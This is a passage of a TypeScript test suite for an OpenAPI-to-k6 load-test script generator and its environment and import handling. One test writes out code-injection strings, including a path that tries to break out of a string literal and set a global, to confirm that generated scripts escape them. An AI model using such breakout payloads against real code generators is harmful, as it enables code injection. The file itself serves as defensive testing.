                name: { type: string, example: "{{petName}}" }
                id: { type: integer, readOnly: true }
      responses:
        "201": { description: created }
`;

describe("documents", () => {
  test("parses YAML and lists operations and Scalar scripts", () => {
    const doc = parseSource(PETSTORE);
    expect(listOperations(doc).map((op) => op.key)).toEqual(["get /pets/{id}", "post /pets/{id}"]);
    expect(extractScripts(doc)).toEqual({
      "get /pets/{id}": { preRequest: 'pm.request.headers.set("x", "1")', postResponse: "" },
    });
  });

  test("reports unreadable sources", () => {
    expect(() => parseSource("")).toThrow("empty");
    expect(() => parseSource("{nope")).toThrow("not valid JSON or YAML");
    expect(() => parseSource("- 1\n- 2")).toThrow("object");
  });

  test("injects exactly the selected environment with session values on top", () => {
    const environment: Environment = {
      id: "e1",
      name: "Staging",
      color: "#112233",
      variables: [
        { key: "token", value: "PLACEHOLDER", secret: true, enabled: true },
        { key: "off", value: "x", secret: false, enabled: false },
      ],
    };
    const content = scalarContent({ openapi: "3.1.0" }, environment, {
      token: "PLACEHOLDER_VALUE",
    });
    expect(content["x-scalar-active-environment"]).toBe("Staging");
    expect(content["x-scalar-environments"]).toEqual({
      Staging: { color: "#112233", variables: [{ name: "token", value: "PLACEHOLDER_VALUE" }] },
    });
    expect(scalarContent({}, null, {})["x-scalar-active-environment"]).toBe(SESSION_ENVIRONMENT);
  });

  test("import detects the document kind", () => {
    expect(interpretSource(PETSTORE, null, "x").kind).toBe("openapi");
    expect(
      interpretSource(
        JSON.stringify({
          name: "Env",
          values: [{ key: "a", value: "1" }],
          _postman_variable_scope: "environment",
        }),
        null,
        "x",
      ).kind,
    ).toBe("postman-environment");
    expect(() => interpretSource('{"hello":"world"}', null, "x")).toThrow("isn't an OpenAPI");
  });
});

/** Compile (without running) a generated k6 script to prove user strings can't break out of literals. */
function compiles(code: string): boolean {
  const body = code
    .replace(/^import .*$/gm, "")
    .replace("export const options", "const options")
    .replace("export default function", "function main");
  new Function("__ENV", "http", "check", "group", "sleep", "encoding", body);
  return true;
}

describe("k6 generator", () => {
  test("uses server defaults, path examples, auth from __ENV and schema samples", () => {
    const doc = parseSource(PETSTORE);
    const environment: Environment = {
      id: "e",
      name: "Dev",
      color: null,
      variables: [
        { key: "petName", value: "Rex", secret: false, enabled: true },
        { key: "AUTH_TOKEN", value: "PLACEHOLDER", secret: true, enabled: true },
      ],
    };
    const { code, requiredVariables } = generateK6Script(
      doc,
      listOperations(doc),
      environment,
      DEFAULT_K6_OPTIONS,
    );
    expect(code).toContain('baseUrl("https://eu.pets.example/v1")');
    expect(code).toContain('path("/pets/{id}", {"id":"3"})');
    expect(code).toContain('"Authorization":"Bearer {{AUTH_TOKEN}}"');
    expect(code).toContain('fill("{\\"name\\":\\"{{petName}}\\"}")');
    expect(code).toContain('"petName": "Rex"');
    expect(code).not.toContain("PLACEHOLDER");
    expect(code).toContain("r.status === 201");
    expect(requiredVariables).toEqual(["AUTH_TOKEN"]);
    expect(code).not.toContain("127.0.0.1");
    expect(compiles(code)).toBe(true);
  });

  test("requires BASE_URL when the document has no absolute server", () => {
    const doc = { openapi: "3.1.0", paths: { "/x": { get: { responses: {} } } } };
    const { code, requiredVariables } = generateK6Script(
      doc,
      listOperations(doc),
      null,
      DEFAULT_K6_OPTIONS,
    );
    expect(requiredVariables).toEqual(["BASE_URL"]);
    expect(code).toContain("r.status < 400");
  });

  test("hostile names stay inside string literals", () => {
    const evil = '/x");globalThis.pwned=1;("';
    const doc = {
      openapi: "3.1.0",
      // biome-ignore lint/suspicious/noTemplateCurlyInString: the placeholder is the hostile payload
      servers: [{ url: "https://a.example/`${process}`" }],
      paths: {
        [evil]: {
          get: { parameters: [{ name: "q", in: "query", example: "\u2028');x('" }], responses: {} },
        },
      },
    };
    const { code } = generateK6Script(doc, listOperations(doc), null, DEFAULT_K6_OPTIONS);
    expect(compiles(code)).toBe(true);
    expect(code).toContain(JSON.stringify(evil));
  });

  test("validates load options", () => {
    expect(validateK6Options(DEFAULT_K6_OPTIONS)).toBeNull();
    expect(validateK6Options({ ...DEFAULT_K6_OPTIONS, vus: 0 })).toContain("Virtual users");
    expect(validateK6Options({ ...DEFAULT_K6_OPTIONS, duration: "5 minutes" })).toContain(
      "Duration",
    );
    expect(validateK6Options({ ...DEFAULT_K6_OPTIONS, maxErrorRate: 2 })).toContain("error-rate");
  });
});
